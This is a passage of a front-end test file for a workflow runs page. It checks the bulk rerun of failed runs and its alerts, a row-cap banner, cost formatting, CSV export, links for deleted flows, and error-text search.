      expect(screen.getByRole('button', { name: /rerun all failed/i })).toBeInTheDocument();
    });

    it('is hidden without FLOW_EXECUTE even when a flow filter is active', async () => {
      grantExecute = false;
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      expect(screen.queryByRole('button', { name: /rerun all failed/i })).toBeNull();
    });

    it('invalidates the runs list on success so the enqueued runs appear', async () => {
      const invalidateSpy = vi.spyOn(queryClient, 'invalidateQueries');
      vi.mocked(client.post).mockResolvedValue({ data: { accepted: ['new-run-1'], rejected: [] } });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);

      await waitFor(() =>
        expect(invalidateSpy).toHaveBeenCalledWith({ predicate: expect.any(Function) as unknown }),
      );
    });

    it('asks first, and reruns the failed and timed-out runs of the list, but no cancelled one (web-049-04)', async () => {
      vi.mocked(client.post).mockResolvedValue({ data: { accepted: ['a', 'b'], rejected: [] } });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await user.click(screen.getByRole('button', { name: /rerun all failed/i }));
      expect(await screen.findByRole('dialog')).toHaveTextContent(/2 failed or timed-out runs.*Cancelled runs are left out/);
      expect(client.post).not.toHaveBeenCalled();
      await user.click(screen.getByRole('button', { name: 'Rerun' }));

      await waitFor(() => expect(client.post).toHaveBeenCalledWith('/organizations/org-1/runs/rerun-bulk', { flowRunIds: ['late', 'failed'] }));
      await waitFor(() => expect(screen.queryByRole('dialog')).not.toBeInTheDocument());
    });

    it('starts no more at once than svc allows, and says so', async () => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: Array.from({ length: 110 }, (_, i) => ({ ...mockRuns[0]!, flowRunId: `r${i}`, status: RunStatusENUM.FAILED })),
        isLoading: false,
        isError: false,
      } as unknown as RunsQueryResult);
      vi.mocked(client.post).mockResolvedValue({ data: { accepted: ['a'], rejected: [] } });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await user.click(screen.getByRole('button', { name: /rerun all failed/i }));
      expect(await screen.findByRole('dialog')).toHaveTextContent(/At most 100 can be started at once: these are the most recent of 110/);
      await user.click(screen.getByRole('button', { name: 'Rerun' }));
      await waitFor(() => expect((vi.mocked(client.post).mock.calls[0]![1] as { flowRunIds: string[] }).flowRunIds).toHaveLength(100));
    });

    it('says so when no run in the list has failed', async () => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({ data: mockRuns, isLoading: false, isError: false } as unknown as RunsQueryResult);
      const user = userEvent.setup();
      renderPage();
      await pickFlowFilter(user);
      await user.click(screen.getByRole('button', { name: /rerun all failed/i }));
      await waitFor(() => expect(alerts()[0]?.title).toBe('No failed runs to rerun.'));
      expect(screen.queryByRole('dialog')).not.toBeInTheDocument();
    });

    it('reports COUNTS from the {accepted: string[], rejected: object[]} wire shape', async () => {
      // svc returns arrays (BulkRerunResponseDTO). Interpolating them straight
      // into the toast rendered "run-1,run-2 accepted, [object Object] rejected".
      vi.mocked(client.post).mockResolvedValue({
        data: { accepted: ['run-1', 'run-2'], rejected: [{ flowRunId: 'run-3', reason: 'cannot rerun status=RUNNING' }] },
      });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);

      await waitFor(() => expect(alerts()).toHaveLength(1));
      const title = alerts()[0]!.title;
      expect(title).toContain('2');
      expect(title).toContain('1');
      expect(title).not.toContain('run-1');
      expect(title).not.toContain('[object Object]');
    });

    it('uses the success variant when nothing was rejected', async () => {
      vi.mocked(client.post).mockResolvedValue({ data: { accepted: ['a', 'b'], rejected: [] } });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);

      await waitFor(() => expect(alerts()).toHaveLength(1));
      expect(alerts()[0]!.variant).toBe('success');
    });

    it('uses the warning variant for a partial rerun', async () => {
      vi.mocked(client.post).mockResolvedValue({
        data: { accepted: ['a'], rejected: [{ flowRunId: 'b', reason: 'cannot rerun kind=PARTIAL' }] },
      });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);

      await waitFor(() => expect(alerts()).toHaveLength(1));
      expect(alerts()[0]!.variant).toBe('warning');
    });

    it('says that the organization is gone in our words, not in those of svc', () => {
      const rejected = [{ flowRunId: 'b', reason: 'This organization no longer exists, so it cannot start runs.', code: 'ORG_NOT_FOUND' }];
      const { description } = rerunAlertFor({ accepted: [], rejected }, i18n.t, () => {}, () => {});
      expect(description).toBe('The organization no longer exists. (1)');
    });

    it.each([
      ['AGENT_SECRETS_OFF', /not sent to agents/],
      ['AGENT_NOT_ENROLLED', /agent has no key/],
      ['SECRET_NOT_ALLOWED', /not allowed on agents/],
      ['SECRET_UNAVAILABLE', /deleted or turned off/],
      ['RUN_TRIGGER_GONE', /Rerun it alone, in its original version/],
    ])('has words for %s (D16)', (code, words) => {
      expect(rerunAlertFor({ accepted: [], rejected: [{ flowRunId: 'b', reason: 'raw', code }] }, i18n.t, () => {}, () => {}).description).toMatch(words);
    });

    it('uses the error variant when every run was rejected', async () => {
      vi.mocked(client.post).mockResolvedValue({
        data: { accepted: [], rejected: [{ flowRunId: 'b', reason: 'not found in organization' }] },
      });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);

      await waitFor(() => expect(alerts()).toHaveLength(1));
      expect(alerts()[0]!.variant).toBe('error');
    });

    it('says so plainly when the window held no failed runs at all', async () => {
      vi.mocked(client.post).mockResolvedValue({ data: { accepted: [], rejected: [] } });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);

      await waitFor(() => expect(alerts()).toHaveLength(1));
      expect(alerts()[0]!.variant).toBe('info');
      expect(alerts()[0]!.title).toMatch(/no failed runs/i);
    });

    it('does not report a body that drifted from the DTO as a failed rerun', async () => {
      // The route answered 202, so runs WERE enqueued — losing the counts must
      // not turn that into "Failed to rerun. Please try again."
      vi.mocked(client.post).mockResolvedValue({ data: {} });
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);

      await waitFor(() => expect(alerts()).toHaveLength(1));
      expect(alerts()[0]!.variant).not.toBe('error');
    });

    it('disables the button while the POST is in flight and re-enables it after', async () => {
      let resolvePost: (v: { data: { accepted: string[]; rejected: unknown[] } }) => void = () => {};
      vi.mocked(client.post).mockReturnValue(
        new Promise((res) => { resolvePost = res as typeof resolvePost; }),
      );
      const user = userEvent.setup();
      renderPage();

      await pickFlowFilter(user);
      await confirmRerun(user);
      const button = within(screen.getByRole('dialog')).getByRole('button', { name: 'Rerun' });

      expect(button).toBeDisabled();
      resolvePost({ data: { accepted: ['a'], rejected: [] } });
      await waitFor(() => expect(screen.queryByRole('dialog')).not.toBeInTheDocument());
      expect(screen.getByRole('button', { name: /rerun all failed/i })).toBeEnabled();
    });

    const failWith = async (error: Error) => {
      const invalidateSpy = vi.spyOn(queryClient, 'invalidateQueries');
      vi.mocked(client.post).mockRejectedValue(error);
      const user = userEvent.setup();
      renderPage();
      await pickFlowFilter(user);
      await confirmRerun(user);
      await waitFor(() => expect(alerts()).toHaveLength(1));
      expect(invalidateSpy).toHaveBeenCalled();
      return alerts()[0]!;
    };

    it.each([['no answer', undefined], ['a 503', 503]])('%s: says that the runs may have started, and loads the list again (web-916-02)', async (_what, status) => {
      const alert = await failWith(makeAxiosError(status));
      expect(alert.variant).toBe('warning');
      expect(alert.title).toBe("We don't know whether the runs were started");
      expect(alert.description).toMatch(/not started a second time/);
    });

    it('says that too many runs were started in a minute, or why else svc refused (web-916-03)', async () => {
      expect(await failWith(makeAxiosError(429, { error: 'too_many_requests' }))).toMatchObject({ title: 'No run was started', description: expect.stringContaining('last minute') as string });
      cleanup();
      useAlertStore.setState({ alerts: [] });
      expect((await failWith(makeAxiosError(400, { message: 'flowRunIds must be UUIDs' }))).description).toBe('flowRunIds must be UUIDs');
    });

    // D88: svc starts what fits into the minute. "Rerun queued: 1 runs" as a success said nothing of the others.
    it('says how many runs were over the limit, and reruns them on a click, again after a refusal', async () => {
      const sent = () => vi.mocked(client.post).mock.calls.map(([, body]) => (body as { flowRunIds: string[] }).flowRunIds);
      vi.mocked(client.post).mockResolvedValueOnce({ data: { accepted: ['a'], rejected: [], deferred: ['failed'] } });
      const user = userEvent.setup();
      renderPage();
      await pickFlowFilter(user);
      await confirmRerun(user);
      await waitFor(() => expect(alerts()[0]).toMatchObject({ variant: 'warning', ttl: null, description: expect.stringContaining('1 more run was over the limit') as string }));

      vi.mocked(client.post).mockRejectedValueOnce(makeAxiosError(429));
      const { onClick } = alerts()[0]!.action!;
      onClick();
      onClick();
      await waitFor(() => expect(alerts()[0]).toMatchObject({ title: 'No run was started', action: { label: 'Rerun the remaining run' } }));

      vi.mocked(client.post).mockResolvedValueOnce({ data: { accepted: ['b'], rejected: [], deferred: [] } });
      alerts()[0]!.action!.onClick();
      await waitFor(() => expect(alerts()[0]).toMatchObject({ variant: 'success' }));
      expect(alerts()).toHaveLength(1);
      expect(sent()).toEqual([['late', 'failed'], ['failed'], ['failed']]);
    });

    it('a second click on "Rerun" after a fast answer sends nothing, and the message about the rest stays', async () => {
      vi.mocked(client.post).mockResolvedValue({ data: { accepted: ['a'], rejected: [], deferred: ['failed'] } });
      const user = userEvent.setup();
      renderPage();
      await pickFlowFilter(user);
      await user.click(screen.getByRole('button', { name: /rerun all failed/i }));
      const confirm = within(await screen.findByRole('dialog')).getByRole('button', { name: 'Rerun' });
      await user.click(confirm);
      await waitFor(() => expect(alerts()[0]).toMatchObject({ action: { label: 'Rerun the remaining run' } }));
      expect(confirm).toBeInTheDocument(); // it fades out
      await user.click(confirm);
      expect(client.post).toHaveBeenCalledTimes(1);
      expect(alerts()).toMatchObject([{ action: { label: 'Rerun the remaining run' } }]);
    });

    it.each([[[], 0], [[{ flowRunId: 'b', reason: 'raw', code: 'NOT_FOUND' }], 1]])('does not say that something was queued when no run was started (%#)', (rejected) => {
      const alert = rerunAlertFor({ accepted: [], rejected, deferred: ['c'] }, i18n.t, () => {}, () => {});
      expect(alert.title).toBe('Nothing was rerun.');
      expect(alert.description).toMatch(/1 more run was over the limit/);
    });

    it('names the refused runs next to those over the limit', () => {
      const alert = rerunAlertFor({ accepted: ['a'], rejected: [{ flowRunId: 'b', reason: 'raw', code: 'NOT_FOUND' }], deferred: ['c', 'd'] }, i18n.t, () => {}, () => {});
      expect(alert.title).toMatch(/1 accepted, 1 rejected/);
      expect(alert.description).toMatch(/2 more runs were over the limit.*It no longer exists/);
      expect(alert.action?.label).toBe('Rerun the remaining 2');
    });

    it('gives each reason once (web-916-03)', async () => {
      vi.mocked(client.post).mockResolvedValue({
        data: {
          accepted: ['a'],
          rejected: [
            { flowRunId: 'b', reason: 'Run b was rerun already', code: 'ALREADY_RERUN' },
            { flowRunId: 'c', reason: 'Run c was rerun already', code: 'ALREADY_RERUN' },
            { flowRunId: 'd', reason: 'something else' },
            { flowRunId: 'e', reason: 'cannot rerun status=SUCCEEDED', code: 'RUN_SUCCEEDED' },
          ],
        },
      });
      const user = userEvent.setup();
      renderPage();
      await pickFlowFilter(user);
      await confirmRerun(user);
      await waitFor(() => expect(alerts()[0]?.description).toBe('It was rerun already. (2) something else (1) It succeeded. (1)'));
    });

    it('leads to the newer run of one that was rerun already (web half of svc-967-01)', async () => {
      const already = (flowRunId: string, rerunFlowRunId?: string) => ({ flowRunId, reason: 'x', code: 'ALREADY_RERUN', rerunFlowRunId });
      const user = userEvent.setup();
      renderPage();
      await pickFlowFilter(user);
      const ask = async (...rejected: object[]) => {
        useAlertStore.setState({ alerts: [] });
        vi.mocked(client.post).mockResolvedValue({ data: { accepted: ['a'], rejected } });
        await confirmRerun(user);
        await waitFor(() => expect(alerts()).toHaveLength(1));
        return alerts()[0]!.action;
      };
      expect(await ask(already('b'))).toBeUndefined(); // an older svc

      const several = await ask(already('b', 'n1'), already('c', 'n2'));
      expect(several?.label).toBe('Show the newer runs');
      await user.type(screen.getByRole('searchbox'), 'r');
      act(() => several!.onClick());
      expect(screen.getByRole('searchbox')).toHaveValue('');

      const one = await ask(already('b', 'n1'), already('c', 'n1'));
      expect(one?.label).toBe('Show the newer run');
      act(() => one!.onClick());
      expect(navigateMock).toHaveBeenCalledWith('/organizations/org-1/runs/n1/inspect');
    });

    describe('runs that were rerun already (web-916-01)', () => {
      const showRuns = (...wasRerun: boolean[]) =>
        vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
          data: wasRerun.map((was, i) => ({ ...mockRuns[0]!, flowRunId: `r${i}`, status: RunStatusENUM.FAILED, wasRerun: was })),
          isLoading: false,
          isError: false,
        } as unknown as RunsQueryResult);

      it('are left out, and the question says so', async () => {
        showRuns(true, false, true);
        vi.mocked(client.post).mockResolvedValue({ data: { accepted: ['a'], rejected: [] } });
        const user = userEvent.setup();
        renderPage();
        await pickFlowFilter(user);
        await user.click(screen.getByRole('button', { name: /rerun all failed/i }));
        expect(await screen.findByRole('dialog')).toHaveTextContent(/1 failed or timed-out run .*2 runs that were rerun already are left out/);
        await user.click(screen.getByRole('button', { name: 'Rerun' }));
        await waitFor(() => expect(client.post).toHaveBeenCalledWith('/organizations/org-1/runs/rerun-bulk', { flowRunIds: ['r1'] }));
      });

      it('are not asked about when there are no others', async () => {
        showRuns(true, true);
        const user = userEvent.setup();
        renderPage();
        await pickFlowFilter(user);
        await user.click(screen.getByRole('button', { name: /rerun all failed/i }));
        await waitFor(() => expect(alerts()[0]?.title).toBe('All failed runs in the list were rerun already.'));
        expect(screen.queryByRole('dialog')).not.toBeInTheDocument();
      });
    });
  });

  // ── ST-UX-1 cap banner ───────────────────────────────────────────────────
  describe('run-cap banner (ST-UX-1)', () => {
    function mockRunCount(n: number) {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: Array.from({ length: n }, (_, i) => ({
          ...mockRuns[0]!,
          flowRunId: `run-${i}`,
        })) as unknown as RunsQueryResult['data'],
        isLoading: false,
        isError: false,
        error: null,
      } as RunsQueryResult);
    }

    it('renders when the runs list comes back at the 200-row cap', () => {
      mockRunCount(200);
      render(wrapper({ children: <LogsPage /> }));

      expect(screen.getByRole('status')).toHaveTextContent(/the 200 most recent runs are loaded/i);
    });

    it('does not render below the cap', () => {
      mockRunCount(199);
      render(wrapper({ children: <LogsPage /> }));

      expect(screen.queryByRole('status')).toBeNull();
    });

    it('does not render while the query is still loading', () => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: undefined,
        isLoading: true,
        isError: false,
        error: null,
      } as unknown as RunsQueryResult);
      render(wrapper({ children: <LogsPage /> }));

      expect(screen.queryByRole('status')).toBeNull();
    });
  });

  // ── cost column ──────────────────────────────────────────────────────────
  describe('cost column', () => {
    function renderWithCost(totalCostMicros: string | null) {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: [{ ...mockRuns[0]!, totalCostMicros }] as unknown as RunsQueryResult['data'],
        isLoading: false,
        isError: false,
        error: null,
      } as RunsQueryResult);
      render(wrapper({ children: <LogsPage /> }));
      return within(screen.getByRole('table')).getAllByRole('row')[1]!;
    }

    it('rounds a sub-cent cost UP to $0.01 instead of truncating it to $0.00', () => {
      // 1 micro = $0.000001. Truncating (/10000n → 0 cents) rendered "$0.00",
      // claiming a run that cost money was free.
      const row = renderWithCost('1');
      expect(within(row).getByText('$0.01')).toBeInTheDocument();
      expect(within(row).queryByText('$0.00')).toBeNull();
    });

    it('renders a whole-dollar cost exactly', () => {
      const row = renderWithCost('1230000');
      expect(within(row).getByText('$1.23')).toBeInTheDocument();
    });

    it('renders an em-dash when the run has no recorded cost', () => {
      const row = renderWithCost(null);
      expect(within(row).getAllByText('—').length).toBeGreaterThan(0);
      expect(within(row).queryByText(/^\$/)).toBeNull();
    });

    it('keeps full precision beyond Number.MAX_SAFE_INTEGER', () => {
      const row = renderWithCost('12345678901234560001');
      expect(within(row).getByText('$12345678901234.57')).toBeInTheDocument();
    });
  });

  // ── CSV export ───────────────────────────────────────────────────────────
  describe('CSV export', () => {
    let capturedBlobs: Blob[];
    let capturedAnchors: HTMLAnchorElement[];
    let realCreateObjectURL: typeof URL.createObjectURL;
    let realRevokeObjectURL: typeof URL.revokeObjectURL;

    beforeEach(() => {
      capturedBlobs = [];
      capturedAnchors = [];
      realCreateObjectURL = URL.createObjectURL;
      realRevokeObjectURL = URL.revokeObjectURL;
      URL.createObjectURL = vi.fn((b: Blob) => { capturedBlobs.push(b); return 'blob:mock'; });
      URL.revokeObjectURL = vi.fn();
      const realCreateElement = document.createElement.bind(document);
      vi.spyOn(document, 'createElement').mockImplementation(((tag: string, opts?: ElementCreationOptions) => {
        const el = realCreateElement(tag, opts);
        if (tag === 'a') capturedAnchors.push(el as HTMLAnchorElement);
        return el;
      }) as typeof document.createElement);
      // jsdom has no navigation; a real anchor click logs "Not implemented".
      vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
    });

    afterEach(() => {
      URL.createObjectURL = realCreateObjectURL;
      URL.revokeObjectURL = realRevokeObjectURL;
      vi.restoreAllMocks();
    });

    async function exportAndRead(): Promise<string> {
      const user = userEvent.setup();
      await user.click(screen.getByRole('button', { name: /export csv/i }));
      expect(capturedBlobs).toHaveLength(1);
      // Blob.text() runs "UTF-8 decode", which SWALLOWS a leading BOM — decode
      // the raw bytes instead so the BOM assertion is not vacuously true.
      const buf = await capturedBlobs[0]!.arrayBuffer();
      return new TextDecoder('utf-8', { ignoreBOM: true }).decode(buf);
    }

    it('emits a UTF-8 BOM followed by the full header row, including Cost', async () => {
      render(wrapper({ children: <LogsPage /> }));
      const text = await exportAndRead();

      expect(text.startsWith('﻿')).toBe(true);
      expect(text.slice(1).split('\n')[0]).toBe(
        '"Flow","Run ID","Status","Trigger","Enqueued","Started","Finished","Duration","Cost"',
      );
      expect(capturedBlobs[0]!.type).toBe('text/csv;charset=utf-8');
    });

    it('escapes a translated header cell that contains a comma', async () => {
      // A locale whose "Flow" translation contains a comma would otherwise split
      // into two header columns and misalign every row beneath it.
      i18n.addResourceBundle('en', 'runs', { 'list.column.flow': 'Flow, by name' }, true, true);
      try {
        render(wrapper({ children: <LogsPage /> }));
        const text = await exportAndRead();

        const headerLine = text.slice(1).split('\n')[0]!;
        expect(headerLine.startsWith('"Flow, by name","Run ID"')).toBe(true);
        // 9 columns, not 10 — the comma stayed inside its quoted cell.
        expect(headerLine.split('","')).toHaveLength(9);
      } finally {
        i18n.addResourceBundle('en', 'runs', { 'list.column.flow': 'Flow' }, true, true);
      }
    });

    it('writes one row per run with the flow name, id, labels and cost', async () => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: [{ ...mockRuns[0]!, totalCostMicros: '1' }] as unknown as RunsQueryResult['data'],
        isLoading: false,
        isError: false,
        error: null,
      } as RunsQueryResult);
      render(wrapper({ children: <LogsPage /> }));
      const text = await exportAndRead();

      const lines = text.slice(1).split('\n');
      expect(lines).toHaveLength(2);
      const cells = lines[1]!.split(',');
      expect(cells[0]).toBe('"My Cool Flow"');
      expect(cells[1]).toBe('"run-aaa"');
      expect(cells[2]).toBe('"Completed"');
      expect(cells[3]).toBe('"Webhook"');
      // Same ceil-rounded value the on-screen cost cell shows.
      expect(lines[1]!.endsWith('"$0.01"')).toBe(true);
    });

    it('exports only the rows that pass the active filter', async () => {
      const user = userEvent.setup();
      render(wrapper({ children: <LogsPage /> }));
      await user.click(screen.getByRole('button', { name: 'Running' }));

      const text = await exportAndRead();
      const lines = text.slice(1).split('\n');
      expect(lines).toHaveLength(2);
      expect(lines[1]).toContain('"run-bbb"');
      expect(text).not.toContain('run-aaa');
    });

    it('names the file runs-export-<today>.csv', async () => {
      render(wrapper({ children: <LogsPage /> }));
      await exportAndRead();

      const anchor = capturedAnchors.find((a) => a.download.startsWith('runs-export-'));
      expect(anchor?.download).toBe(`runs-export-${new Date().toISOString().slice(0, 10)}.csv`);
      expect(anchor?.href).toBe('blob:mock');
      expect(URL.revokeObjectURL).toHaveBeenCalledWith('blob:mock');
    });
  });

  // ── deleted-flow name (click dead-zone) ──────────────────────────────────
  describe('deleted flow name', () => {
    beforeEach(() => {
      useFlowFilterOptionsMock.mockReturnValue({
        data: [{ flowId: 'flow-1', name: 'My Cool Flow', deletedAt: '2026-01-01T00:00:00Z' }],
        isLoading: false,
      });
    });

    it('renders the name as a run-inspect link rather than an inert span', () => {
      render(wrapper({ children: <LogsPage /> }));

      const links = within(screen.getByRole('table')).getAllByRole('link', { name: 'My Cool Flow' });
      expect(links[0]).toHaveAttribute('href', '/organizations/org-1/runs/run-bbb/inspect');
    });

    it('actually navigates when the deleted flow name is clicked (was a dead zone)', async () => {
      const user = userEvent.setup();
      renderPage();

      const link = within(screen.getByRole('table')).getAllByRole('link', { name: 'My Cool Flow' })[0]!;
      await user.click(link);

      await waitFor(() =>
        expect(screen.getByTestId('probe-path')).toHaveTextContent('/organizations/org-1/runs/run-bbb/inspect'),
      );
    });

    it('does not double-navigate via the row handler (stopPropagation retained)', async () => {
      const user = userEvent.setup();
      render(wrapper({ children: <LogsPage /> }));

      const link = within(screen.getByRole('table')).getAllByRole('link', { name: 'My Cool Flow' })[0]!;
      await user.click(link);

      expect(navigateMock).not.toHaveBeenCalled();
    });
  });

  describe('active flow name', () => {
    it('navigates directly to run-inspect without double-navigating via the row handler', async () => {
      const user = userEvent.setup();
      renderPage();

      const link = within(screen.getByRole('table')).getAllByRole('link', { name: 'My Cool Flow' })[0]!;
      await user.click(link);

      await waitFor(() =>
        expect(screen.getByTestId('probe-path')).toHaveTextContent('/organizations/org-1/runs/run-bbb/inspect'),
      );
      expect(navigateMock).not.toHaveBeenCalled();
    });
  });

  describe('search matches displayed error text', () => {
    it('matches both raw error messages and translated failure reasons', async () => {
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: [
          {
            ...mockRuns[0]!,
            flowRunId: 'run-ok',
            status: RunStatusENUM.SUCCEEDED,
            error: null,
          },
          {
            ...mockRuns[0]!,
            flowRunId: 'run-503',
            status: RunStatusENUM.FAILED,
            error: { type: 'HttpError', message: '503 Service Unavailable' },
          },
          {
            ...mockRuns[0]!,
            flowRunId: 'run-timeout',
            status: RunStatusENUM.TIMED_OUT,
            error: { type: 'timeout', message: 'raw timeout token' },
          },
        ],
        isLoading: false,
        isError: false,
        isPlaceholderData: false,
        refetch: vi.fn(),
      } as unknown as RunsQueryResult);

      const user = userEvent.setup();
      renderPage();

      const searchInput = screen.getByRole('searchbox');
      await user.type(searchInput, '503 service');
      expect(screen.getByTestId('run-row-run-503')).toBeInTheDocument();
      expect(screen.queryByTestId('run-row-run-ok')).not.toBeInTheDocument();
      expect(screen.queryByTestId('run-row-run-timeout')).not.toBeInTheDocument();

      await user.clear(searchInput);
      await user.type(searchInput, 'time limit');
      expect(screen.getByTestId('run-row-run-timeout')).toBeInTheDocument();
      expect(screen.queryByTestId('run-row-run-503')).not.toBeInTheDocument();
      expect(screen.queryByTestId('run-row-run-ok')).not.toBeInTheDocument();
    });

    it('formats runner-prefixed mapper errors using component manifests and makes them searchable', async () => {
      const raw =
        "Component 'core.data-mapper' at vertex 'efb8dd8e-1234' threw: runMapping: $.dueDate → $.dueDate: runPipeline: step 1 (JS) failed: cannot read property 'slice' of undefined";
      vi.mocked(client.get).mockImplementation(async (url: string) => {
        if (url === '/organizations/org-1/components') {
          return {
            data: [
              {
                componentId: 'core.data-mapper',
                vendor: 'core',
                name: 'data-mapper',
                displayName: 'Data Mapper',
                description: '',
                icon: 'Shuffle',
                category: 'LOGIC',
                kind: 'ACTION',
                version: 1,
                changelog: [],
                inputs: [],
                outputs: [],
              },
            ],
          };
        }
        throw new Error(`Unexpected GET ${url}`);
      });
      vi.mocked(useListRunsModule.useListRuns).mockReturnValue({
        data: [
          {
            ...mockRuns[0]!,
            flowRunId: 'run-mapper',
            status: RunStatusENUM.FAILED,
            error: { type: 'Error', message: raw, details: { vertexId: 'efb8dd8e-1234' } },
          },
        ],
        isLoading: false,
        isError: false,
        isPlaceholderData: false,
        refetch: vi.fn(),
      } as unknown as RunsQueryResult);

      const user = userEvent.setup();
      renderPage();

      expect(
        await screen.findByText(
          "Data Mapper, field dueDate: cannot read property 'slice' of undefined. The value was empty.",
        ),
      ).toBeInTheDocument();
      const searchInput = screen.getByRole('searchbox');
      await user.type(searchInput, 'value was empty');
      expect(screen.getByTestId('run-row-run-mapper')).toBeInTheDocument();
    });

    it('gives the flow name column a minimum width and clamps long names to two lines', () => {
      renderPage();
      const link = screen.getAllByRole('link', { name: 'My Cool Flow' })[0]!;
      expect(link).toHaveAttribute('title', 'My Cool Flow');
      expect(link.className).toContain('line-clamp-2');
      const cell = link.closest('td');
      expect(cell?.className).toContain('min-w-[12rem]');
    });
  });
});
